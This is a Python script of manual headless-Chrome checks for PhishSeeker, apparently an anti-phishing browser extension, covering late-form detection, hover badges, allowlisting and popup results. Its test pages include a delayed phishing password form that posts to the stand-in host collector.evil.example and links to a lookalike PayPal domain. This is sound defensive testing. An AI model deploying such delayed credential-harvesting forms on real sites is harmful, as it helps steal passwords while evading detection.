"""Real-browser checks for PhishSeeker. Not part of CI (it needs Chrome); run it by hand.

    npm run build
    python extension/scripts/browser_check.py                       # checks extension/dist/chrome
    python extension/scripts/browser_check.py --ext /path/to/build  # checks another build

It starts a throwaway web server on localhost, loads the built extension into Chrome in headless mode
and checks four things the unit tests cannot reach:

  1. A page that burns through several cheap DOM changes and then adds a real password form that posts
     to another site is still checked (finding PS-02).
  2. The hover badge shows for a real mouse hover and does not show for an event the page made up (PS-03).
  3. "Trust this site" stores the site and the next check reports it as trusted.
  4. The popup can still read a tab's result.

Playwright and Chrome must be installed (pip install playwright; Chrome at /usr/bin/google-chrome,
or pass --chrome). Pages use made-up data only. Exit code 1 if anything fails.
"""

import argparse
import http.server
import socketserver
import sys
import tempfile
import threading
import time
from pathlib import Path

from playwright.sync_api import sync_playwright

PAGES = {
    # A decoy password field, several quiet DOM changes, then the real form that posts to another site.
    "/late-form": """<!doctype html><title>Sign in</title><input type="password" placeholder="decoy">
<script>
for (let i = 0; i < 6; i++) setTimeout(() => document.body.appendChild(document.createElement("div")), 1000 * i);
setTimeout(() => {
  const f = document.createElement("form");
  f.action = "https://collector.evil.example/p";
  f.method = "post";
  f.innerHTML = '<input type="password" name="p"><button>Go</button>';
  document.body.appendChild(f);
}, 7500);
</script>""",
    "/hover": """<!doctype html><title>Links</title><body style="margin:20px;font:16px sans-serif">
<p><a id="real" href="http://paypa1-verify.com/login">real hover target</a></p>
<p><a id="fake" href="http://paypa1-verify.com/signin">synthetic hover target</a></p>
</body>""",
    "/plain": "<!doctype html><title>Plain</title><p>hello</p>",
}
DANGER_RGB = (198, 40, 40)  # the badge colour for "dangerous" (content.js)


class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802
        body = PAGES.get(self.path.split("?")[0])
        self.send_response(200 if body else 404)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write((body or "not found").encode())

    def log_message(self, *args):
        pass


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


results = []


def check(name, ok, detail=""):
    results.append(ok)
    print(("PASS " if ok else "FAIL ") + name + (f" ({detail})" if detail else ""))


def badge_pixels(page):
    from PIL import Image
    import io

    img = Image.open(io.BytesIO(page.screenshot())).convert("RGB")
    return sum(1 for px in img.getdata() if px == DANGER_RGB)


def main():
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--ext", default=str(Path(__file__).resolve().parents[1] / "dist" / "chrome"))
    parser.add_argument("--chrome", default="/usr/bin/google-chrome")
    args = parser.parse_args()

    server = Server(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    threading.Thread(target=server.serve_forever, daemon=True).start()
    base = f"http://localhost:{port}"

    with sync_playwright() as p, tempfile.TemporaryDirectory() as profile:
        ctx = p.chromium.launch_persistent_context(
            profile, executable_path=args.chrome, headless=True, viewport={"width": 900, "height": 500},
            args=[f"--disable-extensions-except={args.ext}", f"--load-extension={args.ext}", "--headless=new", "--no-sandbox"],
        )
        sw = ctx.service_workers[0] if ctx.service_workers else ctx.wait_for_event("serviceworker", timeout=15000)
        ext_id = sw.url.split("/")[2]

        # The extension has no "tabs" permission (by design), so tab URLs are hidden from it. Find a page's
        # tab id by comparing the set of tab ids before and after it is opened.
        tab_ids = {}

        def tab_ids_now():
            return set(sw.evaluate("chrome.tabs.query({}).then(ts => ts.map(t => t.id))"))

        def open_page(url):
            before = tab_ids_now()
            page = ctx.new_page()
            new = tab_ids_now() - before
            assert len(new) == 1, f"expected one new tab, got {new}"
            tab_ids[url] = new.pop()
            page.goto(url)
            return page

        def popup_result(tab_url):
            """Ask the worker for a tab's result the way the popup does (from the popup page)."""
            tid = tab_ids[tab_url]
            ext_page = ctx.new_page()
            ext_page.goto(f"chrome-extension://{ext_id}/popup/popup.html")
            result = ext_page.evaluate("([tabId, url]) => chrome.runtime.sendMessage({type: 'get-result', tabId, url})", [tid, tab_url])
            ext_page.close()
            return tid, result

        # 1. late password form
        url = f"{base}/late-form"
        page = open_page(url)
        page.wait_for_timeout(10000)
        _, result = popup_result(url)
        reasons = " | ".join(result["reasons"]) if result else ""
        check("a password form added after several quiet DOM changes is still checked",
              "different website" in reasons, "the cross-site form reason is present" if "different website" in reasons else f"reasons: {reasons[:120]}")
        page.close()

        # 2. hover badge, real and made-up
        page = open_page(f"{base}/hover")
        page.wait_for_timeout(500)
        before = badge_pixels(page)
        page.dispatch_event("#fake", "mouseover")  # made by page script: isTrusted is false
        page.wait_for_timeout(900)
        synthetic = badge_pixels(page)
        check("an event the page made up does not show the hover badge", synthetic == before, f"badge pixels {synthetic}")
        page.hover("#real")
        page.wait_for_timeout(1200)
        real = badge_pixels(page)
        check("a real hover shows the badge", real > before + 200, f"badge pixels {real}")
        page.screenshot(path=str(Path(tempfile.gettempdir()) / "phishseeker_hover.png"))
        page.close()

        # 3 and 4. popup reads a result, Trust stores the site and the next check says so
        url = f"{base}/plain"
        page = open_page(url)
        page.wait_for_timeout(1500)
        tid, result = popup_result(url)
        check("the popup can read a tab's result", bool(result) and "score" in result)

        popup = ctx.new_page()
        popup.add_init_script(f"chrome.tabs.query = async () => [{{id: {tid}, url: {url!r}}}];")
        popup.goto(f"chrome-extension://{ext_id}/popup/popup.html")
        popup.wait_for_selector("#allow:not([hidden])", timeout=5000)
        popup.click("#allow")
        popup.wait_for_timeout(500)
        allowlist = popup.evaluate("chrome.storage.sync.get('allowlist').then(s => s.allowlist)")
        check("Trust this site stores the site", "localhost" in (allowlist or []), f"allowlist {allowlist}")
        popup.close()

        page.reload()
        page.wait_for_timeout(1500)
        _, result = popup_result(url)
        check("after trusting, the site is reported as trusted", bool(result) and result["level"] == "allowlisted")
        page.close()
        ctx.close()

    server.shutdown()
    ok = all(results)
    print("\n" + ("All checks passed." if ok else "Some checks failed."))
    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
